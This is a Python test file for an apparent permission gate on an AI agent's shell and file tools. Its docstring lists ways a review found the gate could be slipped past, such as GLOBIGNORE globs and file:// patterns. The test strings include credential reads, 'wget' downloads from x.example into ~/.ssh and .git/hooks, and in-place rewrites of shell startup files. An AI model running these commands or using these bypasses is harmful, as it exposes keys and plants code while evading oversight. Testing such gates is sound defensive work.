# -*- coding: utf-8 -*-
"""#494: what the review of PR #239 found the gate let through. GLOBIGNORE (* takes .ssh too), a Glob pattern written as file://,
files run by themselves that were missing (.envrc, .vimrc, .husky …), writing commands it did not read as writing (awk -i inplace,
sponge, tar x -C ~, wget -P, git clone, patch), and a long unclosed [ that took seconds. Read with a made-up HOME, never run."""
import os, sys, tempfile, time, unittest, unittest.mock
from pathlib import Path

FAKE = tempfile.mkdtemp(prefix='zook-494-home-')
os.environ['HOME'] = FAKE  # before the gate is read: its ~ is this folder
ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / 'backend'))
import zook_gate as gate  # noqa: E402


def kinds(line):
    return [k for k, _ in gate.command_boundaries(line)]


class GateLow494(unittest.TestCase):
    def setUp(self):
        self.was = gate._CWD[0]; self.work = tempfile.mkdtemp(prefix='zook-494-work-'); gate._CWD[0] = self.work

    def tearDown(self):
        gate._CWD[0] = self.was

    def test_globignore_lets_star_take_dot_folders(self):
        for line in ('GLOBIGNORE=x; cat ~/*/config', 'export GLOBIGNORE=.:..; cat ~/*/id_rsa', 'GLOBIGNORE=x bash -c "cat ~/*/config"'):
            self.assertIn('secret', kinds(line), line)

    def test_glob_pattern_as_file_url(self):
        for pattern in ('file://%s/.ssh/*' % FAKE, 'file://%s/.s?h/id_*' % FAKE):
            self.assertIn('secret', [k for k, _ in gate.boundaries('Glob', {'pattern': pattern}, self.work)], pattern)

    def test_more_files_run_by_themselves(self):
        for name in ('.envrc', '.bash_aliases', '.vimrc', '.tmux.conf', 'proj/.husky/pre-commit', 'proj/.husky'):
            self.assertIn('system', [k for k, _ in gate.boundaries('Write', {'file_path': os.path.join(FAKE, name), 'content': 'x'}, FAKE)], name)

    def test_writing_commands(self):
        for line in ('awk -i inplace "{print}" ~/.zshrc', 'gawk -iinplace 1 ~/.bashrc', 'awk --include=inplace 1 ~/.vimrc', 'echo x | sponge ~/.zshrc',
                     'sponge -a ~/.bash_aliases', 'tar xf a.tar -C ~', 'tar x -C ~', 'cd ~ && tar xf a.tar', 'unzip a.zip -d ~', 'tar xf a.tar -C ~/.config',
                     'wget -P ~ http://x.example/a', 'wget -P ~/.config/fish http://x.example/config.fish', 'wget --directory-prefix=~ http://x.example/a',
                     'cd ~ && wget http://x.example/.zshrc', 'git clone https://x.example/fish.git ~/.config/fish', 'cd ~/.config && git clone https://x.example/fish.git',
                     'patch -d ~ -p1 -i /tmp/d.diff', 'cd ~ && patch -p1 < /tmp/d.diff'):
            self.assertIn('system', kinds(line), line)

    def test_found_by_review(self):
        self.assertEqual(sorted(kinds('wget -O ~/.zshrc -P ~/.claude http://x.example/a')), ['system'])  # main's line stays, nothing made up
        self.assertIn('system', kinds('wget -O ~/.zshrc https://x.example/.claude.json'))
        for line in ('cd ~/.config && git clone --depth 1 https://x.example/fish.git', 'cd ~/.config && git clone -b main https://x.example/fish.git',
                     'git -C ~/.config clone https://x.example/fish.git', 'tar xf a.tar --directory ~/.config/fish', 'tar xf a.tar --directory ~',
                     'patch --directory ~ -p1 -i d.diff', 'cd ~ && wget x.example/.zshrc'):
            self.assertIn('system', kinds(line), line)
        self.assertIsInstance(gate.command_boundaries('wget "http://["'), list)  # an address that cannot be read: still read, no error
        found = [k for k, _ in gate.boundaries('Glob', {'pattern': 'file://localhost%s/.s?h/config' % FAKE}, self.work)]
        self.assertIn('secret', found)

    def test_writing_elsewhere_is_not_asked(self):
        for line in ('tar xf a.tar -C out', 'wget -P out http://x.example/a', 'git clone https://x.example/a.git out', 'awk -i inplace 1 notes.txt',
                     'sort x | sponge out.txt', 'patch -p1 < d.diff'):
            self.assertEqual(kinds(line), [], line)

    def test_not_writing_is_not_read_as_writing(self):  # PR #242 review: packing or listing, clone as a word, wget --spider
        for line in ('tar czf x.tgz --directory ~ Documents', 'tar -tf a.tar --directory ~', 'git log --grep clone ~/.zshrc', 'git grep clone .envrc',
                     'git checkout -b clone ~/.zshrc', 'wget --spider https://x.example/.zshrc', 'cd ~ && wget --spider https://x.example/.zshrc'):
            self.assertNotIn('system', kinds(line), line)
        self.assertIn('system', kinds('git -c a=b -C ~/.config clone https://x.example/fish.git'))

    def test_codex_review_of_1253624(self):
        for line in ('tar xf a.tar --directory ~/.claude', 'tar xf a.tar -C ~/.claude'):  # 1: Zook's own checks, as -C
            self.assertIn('guard', kinds(line), line)
        self.assertIn('system', kinds('patch -d/etc -p1 -i d.diff'))
        self.assertIn('system', kinds('cd ~ && wget -c https://x.example/.zshrc'))  # 2: wget's -c takes no value
        with open(os.path.join(self.work, 's.sh'), 'w') as f: f.write('GLOBIGNORE=x; cat ~/*/config\n')  # 3: the script's own GLOBIGNORE
        self.assertIn('secret', kinds('cat ~/*/config; bash s.sh'))
        self.assertEqual(kinds('git clone /opt/repos/demo.git out'), [])  # 4: the source is read, not written
        self.assertIn('system', kinds('git clone /opt/repos/demo.git ~/.config/fish'))
        self.assertEqual(kinds("awk '/inplace/ {print}' ~/.vimrc"), [])  # 5: only the inplace extension writes
        for line in ('awk -i inplace 1 ~/.vimrc', 'awk -iinplace 1 ~/.vimrc', 'gawk --include inplace 1 ~/.vimrc', 'awk -i inplace.awk 1 ~/.vimrc'):
            self.assertIn('system', kinds(line), line)

    def test_release_review_of_23e7a2a(self):
        data = os.path.join(FAKE, 'zook-data'); bot = os.path.join(data, 'workspaces', 'Bot'); os.makedirs(os.path.join(bot, 'proj'), exist_ok=True)
        was = os.environ.get('ZOOK_DATA_DIR'); os.environ['ZOOK_DATA_DIR'] = data
        try:
            with unittest.mock.patch.object(gate, 'ask', return_value=True):  # 1: a card stays a card, never 「檔案在檢查時變動了」
                for line in ('cd $D && wget https://x.example/a.pdf', 'cd "$(mktemp -d)" && wget https://x.example/a.tgz && tar xzf a.tgz', 'cd $PROJ && wget https://x.example/a.pdf'):
                    self.assertEqual(gate.decide('Bash', {'command': line}, bot), (True, ''), line)
            for line in ('patch -p1 < d.diff', 'patch --version', 'wget -P . https://x.example/a.pdf', 'cd proj && patch -p1 < ../d.diff'):  # 2: a Bot's own work
                self.assertEqual([k for k, _ in gate.boundaries('Bash', {'command': line}, bot)], [], line)
        finally:
            if was is None: os.environ.pop('ZOOK_DATA_DIR', None)
            else: os.environ['ZOOK_DATA_DIR'] = was
        os.makedirs(os.path.join(FAKE, 'proj'), exist_ok=True)
        self.assertEqual([k for k, _ in gate.boundaries('Bash', {'command': 'patch --version'}, FAKE)], [])  # only prints
        for line in ('cd proj && tar xf a.tar', 'cd proj && unzip a.zip'):  # 3: unpacked in proj, not in the home folder it started in
            self.assertEqual([k for k, _ in gate.boundaries('Bash', {'command': line}, FAKE)], [], line)
        found = gate.boundaries('Bash', {'command': 'wget -P .git/hooks http://x.example/.zshrc'}, self.work)  # 4: each place once, fits a card
        self.assertEqual([k for k, _ in found], ['system']); self.assertLessEqual(len(found[0][1]), gate.MAX_TITLE, found)
        self.assertEqual(found[0][1].count('.git/hooks'), 1, found)
        start = time.process_time(); kinds('git ' + '-C a ' * 200 + 'clone ' + 'u ' * 200)  # 5: linear
        self.assertLess(time.process_time() - start, 2)
        for line in ('cd ~ && wget -oOUT.log http://x.example/.zshrc', 'cd ~ && wget -UOpera http://x.example/.zshrc'):  # 6: -o's value, not -O
            self.assertIn('system', kinds(line), line)

    def test_release_review_of_adffc59(self):
        os.makedirs(os.path.join(FAKE, 'proj'), exist_ok=True)
        asked = lambda line, cwd: (lambda m: (gate.decide('Bash', {'command': line}, cwd), m.call_args and [k for k, _ in m.call_args[0][0]]))
        for line in ('wget -P ~/.ssh https://x.example/authorized_keys', 'wget -qP ~/.aws https://x.example/credentials', 'cd ~ && wget https://x.example/.netrc',
                     'wget --directory-prefix ~/.ssh https://x.example/a', 'wget -P .ssh https://x.example/a', 'git clone https://x.example/.netrc',
                     'cd $D && wget https://x.example/a.pdf'):  # A: a key's place is asked, through decide()
            with unittest.mock.patch.object(gate, 'ask', return_value=True) as m:
                self.assertEqual(gate.decide('Bash', {'command': line}, FAKE), (True, ''), line)
                self.assertIn('secret', [k for k, _ in m.call_args[0][0]], line)
        for line in ('cd proj && make && cd ~ && tar xf a.tar', 'cd /tmp && wget https://x.example/a.tgz && cd ~ && tar xzf /tmp/a.tgz',
                     'cd missing; tar xf a.tar', '(cd proj); patch -p1 < d.diff'):  # B: back in the home folder, or maybe never left it
            self.assertIn('system', [k for k, _ in gate.boundaries('Bash', {'command': line}, FAKE)], line)
        self.assertEqual([k for k, _ in gate.boundaries('Bash', {'command': 'cd proj && tar xf a.tar'}, FAKE)], [])
        found = gate.boundaries('Bash', {'command': 'git -C /tmp -C ~/.config clone https://x.example/fish.git'}, FAKE)  # C: ~ read as home
        self.assertNotIn('/~/', ' '.join(t for _, t in found)); self.assertIn('system', [k for k, _ in found])
        self.assertIn('system', [k for k, _ in gate.boundaries('Bash', {'command': 'patch -p1 -i -v'}, FAKE)])  # -v is -i's value
        found = gate.boundaries('Bash', {'command': 'cd ~ && wget -oOUT.log http://x.example/.zshrc'}, self.work)
        self.assertEqual(found[0][1].count('.zshrc'), 1, found)

    def test_many_new_lines_never_let_through(self):  # release review of f0fb03f: too many for one card is refused, never let through
        def check(line, where):
            with unittest.mock.patch.object(gate, 'ask', return_value=True) as m:
                ok, why = gate.decide('Bash', {'command': line}, FAKE)
            if m.called: self.assertIn(where, ' '.join(t for _, t in m.call_args[0][0]), line[:60])  # a card names it
            else: self.assertFalse(ok, line[:60]); self.assertFalse(why.startswith('檔案在檢查時變動了'), why)  # or asks to split it
        for n in (10, 11, 20, 40):
            check('; '.join('wget -P ~/.ssh https://x.example/k%d' % i for i in range(n)), '.ssh')
        for n in (1, 11, 30):
            check('; '.join('wget -P ~/proj%d/.git/hooks https://x.example/pre-commit' % i for i in range(n)), '.git/hooks')
        check('wget -P ~/.ssh https://x.example/authorized_keys; ' + '; '.join('rm f%d' % i for i in range(10)), '.ssh')
        for line in ('unzip -l a.zip', 'unzip -t a.zip', "awk -i inplace '{print}' notes.txt"):  # listing; the program is no file
            self.assertEqual([k for k, _ in gate.boundaries('Bash', {'command': line}, FAKE)], [], line)

    def test_release_review_of_8f556f3(self):
        os.makedirs(os.path.join(FAKE, 'proj'), exist_ok=True); os.makedirs(os.path.join(FAKE, 'My Project'), exist_ok=True)
        def asked(line):
            with unittest.mock.patch.object(gate, 'ask', return_value=True) as m:
                ok, why = gate.decide('Bash', {'command': line}, FAKE)
            return (m.call_args[0][0] if m.called else None), ok, why
        for line in ('cd proj && tar xzf a.tgz 2>&1 | tail -3', 'cd proj && unzip -q a.zip 2>&1', 'cd proj && tar xf a.tar &> log', 'cd "My Project" && tar xf a.tar'):
            self.assertEqual(asked(line), (None, True, ''), line)  # 1: unpacked in the project only
        for line in ("awk -i inplace --source='{print}' ~/.zshrc", "awk -i inplace -e'{print}' ~/.zshrc", 'unzip -Pletmein a.zip -d ~'):
            card = asked(line)[0]  # 2: the program given by -e/--source; -P's letters are a password, not -l
            self.assertTrue(card and 'system' in [k for k, _ in card], line)
        for line, most in (('cd proj && ' + ' && '.join(['true'] * 800), 0.5), ('sponge ' + ' '.join('.husky/f%d' % i for i in range(400)), 4)):
            start = time.process_time(); gate.decide('Bash', {'command': line}, FAKE)  # 3: no quadratic work
            self.assertLess(time.process_time() - start, most, line[:30])

    def test_long_unclosed_bracket_is_quick(self):
        for path in ('[' * 20000, ']' + '[' * 20000, '[a' * 10000, '[[:a' * 5000, 'x/' + '[' * 20000 + '/y*'):
            start = time.time(); gate._secret_glob(path)
            self.assertLess(time.time() - start, 0.5, path[:8])
        self.assertTrue(gate._secret_glob('~/.[s]sh/id_*')); self.assertTrue(gate._secret_glob('~/.s[[:lower:]]h/' + '[' * 300))


if __name__ == '__main__':
    unittest.main()
